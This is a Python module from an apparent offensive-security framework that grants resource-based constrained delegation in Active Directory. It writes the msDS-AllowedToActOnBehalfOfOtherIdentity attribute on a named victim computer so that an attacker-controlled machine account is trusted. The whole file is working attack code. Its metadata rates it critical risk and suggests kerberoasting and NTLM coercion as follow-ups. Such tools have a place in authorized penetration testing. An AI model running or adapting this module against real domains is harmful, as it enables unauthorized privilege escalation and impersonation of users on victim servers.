#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Grant RBCD on a victim computer to an attacker-controlled computer account (LDAP)."""

from __future__ import annotations

from ldap3 import MODIFY_REPLACE

from kittysploit import *
from lib.protocols.ldap.ldap_post_client import LdapPostClient
from lib.protocols.ldap.rbcd import LdapRbcdMixin


class Module(Post, LdapPostClient, LdapRbcdMixin):
    __info__ = {
        "name": "LDAP RBCD Grant",
        "description": (
            "Writes msDS-AllowedToActOnBehalfOfOtherIdentity on a victim computer "
            "to trust an attacker machine account (resource-based constrained delegation)."
        ),
        "author": "KittySploit Team",
        "session_type": SessionType.LDAP,
        "tags": ["ad", "ldap", "rbcd", "delegation"],
        "agent": {
            "risk": "critical",
            "effects": ["account_modification"],
            "approval_required": True,
            "chain": {
                "consumes_capabilities": ["ldap_access"],
                "suggested_followups": [
                    "post/ldap/gather/kerberoast",
                    "post/smb/manage/ntlm_coerce",
                ],
            },
        },
    }

    victim_computer = OptString("", "Victim computer sAMAccountName (e.g. SRV01)", True)
    attacker_computer = OptString("", "Attacker-controlled computer account (e.g. EVIL01)", True)
    dry_run = OptBool(True, "Resolve SIDs and print SD only", False)
    merge_existing = OptBool(True, "Preserve existing RBCD ACEs when possible", False)

    def run(self):
        self.get_ldap_connection()
        victim = str(self.victim_computer or "").strip()
        attacker = str(self.attacker_computer or "").strip()
        if not victim or not attacker:
            print_error("Set victim_computer and attacker_computer")
            return False

        victim_entry = self.computer_entry(victim)
        attacker_sid = self.sid_bytes_for_computer(attacker)
        if not victim_entry:
            print_error(f"Victim not found: {victim}")
            return False

        dn = self.attr_str(victim_entry, "distinguishedName")
        existing_raw = self.attr_list(victim_entry, "msDS-AllowedToActOnBehalfOfOtherIdentity")
        existing = b""
        if existing_raw:
            raw = existing_raw[0]
            existing = raw if isinstance(raw, bytes) else bytes(raw)

        if self.merge_existing and existing:
            sd = self.merge_with_existing(existing, attacker_sid)
        else:
            sd = self.grant_sd(attacker_sid)

        print_status(f"Victim DN: {dn}")
        print_info(f"Attacker SID bytes length: {len(attacker_sid)} | SD length: {len(sd)}")
        if self.dry_run:
            print_warning("dry_run=true — no LDAP modify")
            return self.module_result(success=True, data={"dn": dn, "sd_len": len(sd)})

        ok = self.modify_entry(
            dn,
            {"msDS-AllowedToActOnBehalfOfOtherIdentity": [(MODIFY_REPLACE, [sd])]},
        )
        if ok:
            print_success("RBCD attribute updated")
        return self.module_result(success=ok, data={"victim": victim, "attacker": attacker})